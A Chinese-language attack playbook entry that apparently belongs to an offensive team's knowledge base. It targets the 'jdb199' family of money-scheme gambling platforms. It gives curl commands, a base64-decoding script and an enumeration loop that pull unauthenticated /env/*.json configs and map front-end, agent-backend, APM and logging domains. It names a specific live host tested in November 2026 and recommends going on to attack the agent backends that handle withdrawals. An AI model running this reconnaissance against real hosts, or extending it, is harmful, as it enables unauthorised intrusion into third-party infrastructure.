# jdb199 系资金盘 /env/*.json 匿名配置泄露（ENV_LOCATION 静态分发）

## 适用条件
- 目标为 jdb199 系（同族白标盘极多）H5 / player 客户端，前端 JS 里有 `ENV_LOCATION` / `/env/` 之类 bootstrap 配置分发地址。
- 该主机为纯静态 CDN：响应头常见 `server: Byte-nginx`、`x-bdcdn-cache-*`（字节跳动 CDN 系）或 whecloud 系回源，无鉴权、无签名、无 Referer 校验。
- 零账号、零 Cookie、零 token。执行机若挂系统代理/代理池，**必须** `curl --noproxy '*'`（Python `requests(trust_env=False)`），否则拿到代理页造成假 200——这是本类目标第一大误判源。
- 只发只读 GET，勿碰 `api/logs` 等写接口（那是另一条 finding：日志收集器匿名写 + DB 错误回显）。

## 端点
| 路径 | 内容 |
|---|---|
| `/env/loggerConfig.json` | base64（首字符为噪声），解出各环境统一使用的 logger 地址 + `realtimeCollect` 环境清单 |
| `/env/<env>.json`（rd / qa / api_demo / gcp247as / gcp1688 / gtf_rd ...） | 该环境的 web / agent / st / ba 四类域名池 + `envObj` 内部服务地址 |

`<env>.json` 结构（字段名固定，可直接按字段判真伪）：
```json
{
  "web":   {"domains": ["..."]},        // 前台落地/会员站
  "agent": {"domains": ["..."]},        // 代理后台（ag/bag 前缀）
  "st":    {"domains": ["..."]},
  "ba":    {"domains": ["..."]},
  "envObj": {
    "memberSystemUI":  "...",            // 会员中心
    "achievementUI":   "...",            // 成就/活动 UI
    "sidebetServer":   "...",            // 串关/边注
    "apmServer":       "...",            // APM
    "jobServer":       "...",            // 任务/事件
    "gamePages":       "...",            // 游戏聚合页
    "aggregatorPages": "..."             // 聚合器页
  }
}
```

## 复现步骤

### 1) 定性：loggerConfig 匿名可读
```bash
curl -sk --noproxy '*' -D- -o loggerConfig_raw.txt \
  "https://<ENV_HOST>/env/loggerConfig.json"
```
判据：`HTTP/2 200`、`content-type: application/json`、body 为 base64 串（首字符常常是噪声字节）。

### 2) 解码（先去 1 字节；失败再试偏移 0/2）
```bash
python3 - <<'PY'
import base64, json, re, sys
raw = open('loggerConfig_raw.txt').read().strip()
for off in (1, 0, 2):
    try:
        s = re.sub(r'[^A-Za-z0-9+/=]', '', raw[off:])
        s += '=' * (-len(s) % 4)
        obj = json.loads(base64.b64decode(s))
        print('offset', off, json.dumps(obj, ensure_ascii=False, indent=2))
        break
    except Exception as e:
        print('offset', off, 'fail:', e)
PY
```
命中特征：
```json
{"logger":{"rd":"https://<collector>/api/logs",
           "gcp247as":"https://<collector>/api/logs", "...": "..."},
 "realtimeCollect":["rd","qa","api_demo","gcp247as","gcp1688","gtf_rd","..."]}
```
→ 这一步同时给出「所有环境名」，下一步的 `<env>` 不用猜。

### 3) 批量拉各环境域名池
```bash
for e in rd qa gcp247as gcp1688 gtf_rd; do
  curl -sk --noproxy '*' -o "env_$e.json" "https://<ENV_HOST>/env/$e.json"
  printf '%-10s %s bytes\n' "$e" "$(wc -c < env_$e.json)"
done
```
判据（任一条成立即确认）：
- 200 且 body 含 `"web"`/`"agent"`/`"st"`/`"ba"` 的 `domains` 数组；
- 含 `envObj` 且其中出现会员中心 / 聚合页 / APM / 任务 / 游戏线路域名。

### 4) 汇总成资产清单
```bash
python3 - <<'PY'
import json, glob
seen = {}
for f in glob.glob('env_*.json'):
    d = json.load(open(f))
    for k in ('web','agent','st','ba'):
        for dom in d.get(k, {}).get('domains', []):
            seen.setdefault(dom, set()).add(k)
    for k, v in d.get('envObj', {}).items():
        seen.setdefault(v, set()).add('envObj:' + k)
for dom, kinds in sorted(seen.items()):
    print(','.join(sorted(kinds)).ljust(24), dom)
PY
```
`agent` 分组的域名直接作为代理后台入口候选（实测形如 `ag01-03.*`、`bag12/13.*`、`eag12/13.*`），下一步打 `https://<agent_domain>/agent/` 看是否为 AgentPC 同构代理台（SSR 页面可能内联推送密钥，见知识库 AgentPC 条目）。

## 判据 / 证伪
- 成立：`/env/*.json` 返 200，且 body 含 `domains` 或 `envObj` 字段（多宿主多环境均如此，说明是模板化暴露而非单点）。
- 不成立：返 401/403，或 body 是不含上述字段的 HTML/错误页。
- 别把 404 当阴性：该配置只挂在现役 ENV_LOCATION 分发上；同族 CloudFront 侧同一路径已 404。
- 别被根路径 403 误导：实测宿主根 `/` 返 403（nginx），但 `/env/*.json` 全部 200。

## 实测实例（第三个 ENV 宿主，2026-11-13）
- 宿主：`dleggcc25.gxballen88.com`（CNAME → `*.app.jdbcdn.net` → whecloud 静态 CDN；根路径 403，`/env/*.json` 200）
- 同一宿主可取到的环境配置（14 份）：`rd`、`qa`、`api_demo`、`api_demo_2`、`gcp247as`、`gcp247soam`、`gcp1688`、`gtf_rd`、`gtf_qa`、`gtf_test`、`gtf_test_2`、`gtf_g7soam`、`gtf_gxt`，外加 `loggerConfig`
- 实测尺寸：gcp1688.json 4545B、rd.json 3865B、gcp247soam.json 1441B、api_demo.json 1761B
- 暴露的 `envObj` 典型值：memberSystemUI / achievementUI / apmServer / sidebetServer / gamePages / aggregatorPages / jobServer（内部服务各自独立域名，非同一主域）
- `agent.domains` 形如 `eag12.<品牌池>.net`、`eag13.<品牌池>.com`；`web.domains` 形如 `web01-03.<品牌池>.com`、`ag01-03.<品牌池>.com`
- 命名空间对照：`/env/gcpas.json`、`/env/gcpas2.json` → 404（白标租户的 env 命名固定，别按前缀瞎猜；以 loggerConfig 的 key 为准）

## 价值
零凭据完成整族资产映射：前台落地站、代理后台（提现/佣金操作面）、静态资源、会员中心、聚合页、APM、任务服务、日志收集器全部一次到手，且跨多个环境、多个 CDN 宿主共用同一套字段结构。后续可直接用代理后台域名 + 同族 /hall/api 判型继续打（本族已有大量匿名读接口条目）。